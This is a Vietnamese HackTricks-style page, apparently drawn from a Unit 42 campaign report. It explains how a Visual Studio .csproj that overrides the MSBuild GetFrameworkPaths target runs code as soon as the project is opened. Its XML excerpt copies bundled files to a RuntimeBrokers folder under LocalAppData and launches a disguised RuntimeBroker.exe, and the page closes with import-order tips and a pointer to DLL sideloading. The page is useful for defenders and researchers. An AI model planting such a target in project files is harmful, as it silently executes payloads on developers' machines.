# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Thực thi MSBuild tại thời điểm thiết kế của dự án Visual Studio

{{#include ../banners/hacktricks-training.md}}

Mở một dự án C# trong Visual Studio không phải là thao tác chỉ đọc. Bản dựng tại thời điểm thiết kế của dự án gọi các target MSBuild được đặt tên để khởi tạo IntelliSense, các tham chiếu và chức năng gỡ lỗi **trước khi** nhà phát triển chọn Xây dựng hoặc Chạy. `GetFrameworkPaths` là một trong những target đó. Một dự án định nghĩa lại target này có thể biến việc tải dự án thành thao tác thực thi mã trong ngữ cảnh người dùng mà không cần nhấp vào payload riêng.<sup>[[1]](#references)[[2]](#references)</sup>

Dự án được báo cáo khai báo các tệp tài nguyên, sau đó dùng `MakeDir`, `Copy` và `Exec` bên trong target thay thế để đưa payload đặt cùng thư mục vào vị trí cần thiết rồi khởi chạy payload đó. Trích đoạn rút gọn này giữ nguyên luồng thực thi được thể hiện trong Hình 6 của nguồn; nó phải nằm bên trong một tệp `.csproj`, không phải trong một tệp XML độc lập.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Thứ tự import rất quan trọng:** MSBuild sử dụng định nghĩa *cuối cùng* của một target. Không thể đảm bảo một target được viết trong tệp dự án sẽ thay thế target của Microsoft nếu một import ở phía sau định nghĩa lại target đó. Các dự án kiểu SDK sử dụng `<Project Sdk="...">` ngầm import các target của SDK sau phần thân dự án, vì vậy hãy kiểm tra thứ tự import đã được đánh giá thay vì cho rằng cách ghi đè chính xác này sẽ hoạt động trong mọi dự án. `MSBuild.exe -preprocess:expanded.xml project.csproj` mở rộng các import mà không xây dựng dự án và có thể giúp xác định định nghĩa target có hiệu lực.<sup>[[3]](#references)[[4]](#references)</sup>

Đây là một bề mặt thực thi dự án dành cho nhà phát triển, không phải cài đặt phần mở rộng VSIX và bản thân nó không phải là leo thang đặc quyền. Nếu tệp thực thi được dàn dựng sử dụng một `.exe.config` liền kề độc hại hoặc DLL độc hại, hãy tiếp tục với [chiếm quyền điều khiển AppDomainManager và DLL sideloading](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Unit 42 - Chiến dịch Blinder Tunnel nhắm vào cơ sở hạ tầng của Iraq](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Tích hợp Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Các target của MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Tài liệu tham khảo dòng lệnh MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
